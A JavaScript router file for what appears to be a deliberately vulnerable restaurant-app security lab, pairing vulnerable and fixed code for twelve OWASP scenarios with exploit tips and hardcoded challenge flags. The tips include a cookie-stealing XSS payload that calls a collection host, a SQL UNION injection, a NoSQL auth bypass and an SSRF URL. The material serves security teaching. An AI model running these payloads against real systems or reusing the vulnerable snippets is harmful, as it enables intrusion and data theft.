const express = require('express');
const { getSwitches, setSwitchOverride, resetSwitchOverrides } = require('../config/securitySwitches');
const { seedDatabase } = require('../seed');

const router = express.Router();

const SCENARIO_CATALOG = [
  {
    switchName: 'SECURE_IDOR',
    title: '1. IDOR / BOLA & Dining Sessions',
    group: 'demo',
    owasp: 'A01',
    verifyCmd: 'node tests/01-idor.js',
    exploitTip: 'Call GET /api/tables/2/orders without a session, or switch /table/1 to /table/2 in the browser.',
    vulnCode: `// VULNERABLE (A01): Direct table lookup with no session check
const orders = await Order.find({ tableNumber: table.tableNumber });
return res.json({ table, orders });`,
    secureCode: `// SECURE (A01): Reject sequential IDs + validate active DiningSession & guestToken
if (isEnabled('SECURE_IDOR') && isNum && !isStaff) {
  return res.status(403).json({ error: 'Sequential table IDs are disabled.' });
}
const session = await DiningSession.findOne({ sessionId });
if (!session || session.guestToken !== guestToken) return res.status(403).end();
if (session.status !== 'OPEN' || session.expiresAt < new Date()) return res.status(403).end();
const idleMs = Date.now() - new Date(session.lastActivityAt).getTime();
if (idleMs > session.idleTimeoutMinutes * 60000) return res.status(403).end();
const orders = await Order.find({ sessionId: session.sessionId });`,
  },
  {
    switchName: 'SECURE_SESSION',
    title: '2. Session Hijacking & Fixation',
    group: 'demo',
    owasp: 'A07',
    verifyCmd: 'node tests/02-session.js',
    exploitTip: 'Read document.cookie in DevTools, pass ?sid=fixed in URL, or replay sid after logout.',
    vulnCode: `// VULNERABLE (A07): No HttpOnly, accepts ?sid from URL, no rotation
res.cookie('sid', req.query.sid || generateSid(), { httpOnly: false });
// Logout only clears client cookie; server session remains valid`,
    secureCode: `// SECURE (A07): HttpOnly + SameSite + rotation on login + DB revocation
sid = generateSid();
res.cookie('sid', sid, { httpOnly: true, sameSite: 'strict', maxAge: 1800000 });
await Session.updateOne({ sid }, { $set: { revoked: true } });`,
  },
  {
    switchName: 'SECURE_XSS',
    title: '3. Stored XSS (Kitchen Note)',
    group: 'demo',
    owasp: 'A05',
    verifyCmd: 'node tests/03-xss.js',
    exploitTip: 'Order with note <img src=x onerror="fetch(\'http://127.0.0.1:4000/steal?c=\'+document.cookie)"> then open /kitchen.',
    vulnCode: `// VULNERABLE (A05): Unescaped HTML in KitchenPage.jsx
<span dangerouslySetInnerHTML={{ __html: o.note }} />`,
    secureCode: `// SECURE (A05): React text escaping + strict Content-Security-Policy
<span>{o.note}</span>
// + helmet({ contentSecurityPolicy: { directives: { scriptSrc: ["'self'"] } } })`,
  },
  {
    switchName: 'SECURE_NOSQL',
    title: '4. NoSQL Injection',
    group: 'demo',
    owasp: 'A05',
    verifyCmd: 'node tests/04-nosql.js',
    exploitTip: 'POST /api/login with {"username":"admin","password":{"$ne":null}} or GET /api/menu?name[$ne]=x.',
    vulnCode: `// VULNERABLE (A05): Raw req.body passed to Mongoose
const user = await User.findOne({ username, password });`,
    secureCode: `// SECURE (A05): Zod string validation + bcrypt hash comparison
const parsed = loginSchema.safeParse(req.body);
const ok = await bcrypt.compare(parsed.data.password, user.passwordHash);`,
  },
  {
    switchName: 'SECURE_SQL',
    title: '5. SQL Injection (Sales Report)',
    group: 'demo',
    owasp: 'A05',
    verifyCmd: 'node tests/05-sql.js',
    exploitTip: "In Admin Sales Report filter by: ' UNION SELECT 1,secret_key,secret_value,0,0,'x' FROM internal_secrets--",
    vulnCode: `// VULNERABLE (A05): SQL string concatenation
const sql = "SELECT * FROM sales_report WHERE item_name LIKE '%" + item + "%' ORDER BY " + sort;
const rows = db.prepare(sql).all();`,
    secureCode: `// SECURE (A05): Parameterized query + ORDER BY allow-list
if (!ALLOWED_SORT_COLUMNS.has(sort)) return res.status(400).json({ error: 'Invalid sort' });
const rows = db.prepare(\`SELECT * FROM sales_report WHERE item_name LIKE ? ORDER BY \${sort}\`).all(\`%\${item}%\`);`,
  },
  {
    switchName: 'SECURE_AUTH',
    title: '6. Brute Force & Weak Auth',
    group: 'demo',
    owasp: 'A07',
    verifyCmd: 'node tests/06-auth.js',
    exploitTip: 'Compare error messages for unknown vs known user, and send 6+ rapid login requests.',
    vulnCode: `// VULNERABLE (A07): User enumeration & no rate limit
if (!exists) return res.status(401).json({ error: 'User not found' });
return res.status(401).json({ error: 'Incorrect password' });`,
    secureCode: `// SECURE (A07): Rate limiter + generic error + strong password policy + TOTP MFA
const loginRateLimiter = rateLimit({ windowMs: 60000, max: 5 });
return res.status(401).json({ error: 'Invalid username or password' });`,
  },
  {
    switchName: 'SECURE_CSRF',
    title: '7. Cross-Site Request Forgery (CSRF)',
    group: 'demo',
    owasp: 'A01',
    verifyCmd: 'node tests/08-csrf.js',
    exploitTip: 'Log in as Cashier on :5173, then open http://127.0.0.1:4000 and click Claim Free Coupon.',
    vulnCode: `// VULNERABLE (A01): State-changing POST relies only on cookie
function csrfProtection(req, res, next) { return next(); }`,
    secureCode: `// SECURE (A01): Verify Origin/Referer + session-bound X-CSRF-Token
if (origin && origin !== allowedOrigin) return res.status(403).json({ error: 'Invalid Origin' });
if (req.headers['x-csrf-token'] !== req.session.csrfToken) return res.status(403).json({ error: 'Invalid CSRF' });`,
  },
  {
    switchName: 'SECURE_SSRF',
    title: '8. Server-Side Request Forgery (SSRF)',
    group: 'demo',
    owasp: 'A01',
    verifyCmd: 'node tests/09-ssrf.js',
    exploitTip: 'In Admin Menu -> Import Image by URL, submit http://internal-service:5000/secrets.',
    vulnCode: `// VULNERABLE (A01/SSRF): Fetches any URL without validation
const response = await fetch(url);`,
    secureCode: `// SECURE (A01/SSRF): HTTPS only + host allow-list + block private/link-local IPs + no redirects
if (parsed.protocol !== 'https:' || !ALLOWED_IMAGE_HOSTS.has(parsed.hostname)) return res.status(403).end();
if (isPrivateOrLinkLocalIp(addr.address)) return res.status(403).end();
const response = await fetch(parsed.toString(), { redirect: 'error' });`,
  },
  {
    switchName: 'SECURE_ROLES',
    title: '9. Dynamic RBAC & Mass Assignment (Exercise)',
    group: 'exercise',
    owasp: 'A01/A08',
    verifyCmd: 'node tests/07-roles.js',
    exploitTip: 'Send X-Role: admin header or POST /api/register with {"role":"admin"}.',
    vulnCode: `// VULNERABLE (A01, A08): Trusts X-Role header & accepts role in /register
const effectiveRole = req.headers['x-role'] || req.session?.role;`,
    secureCode: `// SECURE (A01, A08): Load user + Role permissions from MongoDB on every request
const userDoc = await User.findById(req.session.userId).populate('roleId');
req.permissions = userDoc.roleId.permissions;`,
  },
  {
    switchName: 'SECURE_VALIDATION',
    title: '10. Client-Trusted Input & Prices (Exercise)',
    group: 'exercise',
    owasp: 'A06/A08',
    verifyCmd: 'node tests/10-validation.js',
    exploitTip: 'POST /api/orders with quantity: -5, price: 0.01, total: -10.',
    vulnCode: `// VULNERABLE (A06, A08): Trusts client price, quantity, and total
const order = await Order.create({ items: req.body.items, total: req.body.total });`,
    secureCode: `// SECURE (A06, A08): Zod schema validation + server-side price lookup from MongoDB
const parsed = createOrderSchema.safeParse(req.body);
const menuDoc = await MenuItem.findById(reqItem.menuItemId);
computedTotal += menuDoc.price * reqItem.quantity;`,
  },
  {
    switchName: 'SECURE_ERRORS',
    title: '11. CORS, Headers & Error Leakage (Exercise)',
    group: 'exercise',
    owasp: 'A02/A10',
    verifyCmd: 'node tests/11-errors.js',
    exploitTip: 'Hit GET /api/debug/error or send Origin: http://evil.example.',
    vulnCode: `// VULNERABLE (A02, A10): Reflects any Origin + returns stack traces
app.use(cors({ origin: true, credentials: true }));
return res.status(500).json({ error: err.message, stack: err.stack });`,
    secureCode: `// SECURE (A02, A10): Exact-origin CORS + helmet + generic error with ref ID
app.use(cors({ origin: allowedOrigin, credentials: true }));
return res.status(500).json({ error: 'An unexpected error occurred', ref: errorRef });`,
  },
  {
    switchName: 'SECURE_LOGGING',
    title: '12. Security Logging & Redaction (Exercise)',
    group: 'exercise',
    owasp: 'A09',
    verifyCmd: 'node tests/12-logging.js',
    exploitTip: 'Attempt a failed login and inspect /logs for raw passwords vs redacted JSON.',
    vulnCode: `// VULNERABLE (A09): Logs raw password or nothing on access denials
logSecurityEvent('AUTH_ATTEMPT_RAW', { username, password });`,
    secureCode: `// SECURE (A09): Structured JSON security events with sensitive fields redacted
logSecurityEvent('AUTH_FAILURE', { severity: 'WARN', username, ip: req.ip });`,
  },
];

const CHALLENGES = [
  { id: 'idor-1', title: 'IDOR: Table 2 History', category: 'A01', flag: 'FLAG{idor_table_2_history}' },
  { id: 'idor-2', title: 'IDOR: UUID Previous Guest', category: 'A01', flag: 'FLAG{idor_uuid_prev_guest}' },
  { id: 'nosql', title: 'NoSQL Injection Auth Bypass', category: 'A05', flag: 'FLAG{nosql_injection_auth_bypass}' },
  { id: 'sqli', title: 'SQL Injection UNION Secrets', category: 'A05', flag: 'FLAG{sqli_union_sqlite_secrets}' },
  { id: 'roles', title: 'Mass Assignment Admin Role', category: 'A01/A08', flag: 'FLAG{mass_assignment_admin_role}' },
  { id: 'csrf', title: 'CSRF Cashier Refund', category: 'A01', flag: 'FLAG{csrf_cashier_refund_forged}' },
  { id: 'ssrf', title: 'SSRF Internal Service Secrets', category: 'A01', flag: 'FLAG{ssrf_internal_service_secrets}' },
  { id: 'validation', title: 'Client-Trusted Price Tampering', category: 'A06/A08', flag: 'FLAG{client_trusted_price_tampering}' },
];

const solvedIds = new Set();

router.get('/lab/state', (_req, res) => {
  res.json({
    switches: getSwitches(),
    scenarios: SCENARIO_CATALOG,
    challenges: CHALLENGES.map((c) => ({
      id: c.id,
      title: c.title,
      category: c.category,
      solved: solvedIds.has(c.id),
    })),
    solvedCount: solvedIds.size,
    totalChallenges: CHALLENGES.length,
  });
});

router.post('/lab/submit-flag', (req, res) => {
  const submitted = String(req.body?.flag || '').trim();
  const match = CHALLENGES.find((c) => c.flag === submitted);
  if (!match) {
    return res.status(400).json({ ok: false, error: 'Incorrect flag' });
  }
  solvedIds.add(match.id);
  return res.json({ ok: true, challenge: { id: match.id, title: match.title }, solvedCount: solvedIds.size });
});

router.post('/lab/switches', (req, res) => {
  const { name, enabled } = req.body || {};
  setSwitchOverride(String(name), Boolean(enabled));
  return res.json({ switches: getSwitches() });
});

router.post('/lab/reset', async (_req, res, next) => {
  try {
    resetSwitchOverrides();
    solvedIds.clear();
    await seedDatabase({ force: true });
    return res.json({ ok: true, switches: getSwitches() });
  } catch (err) {
    return next(err);
  }
});

module.exports = router;
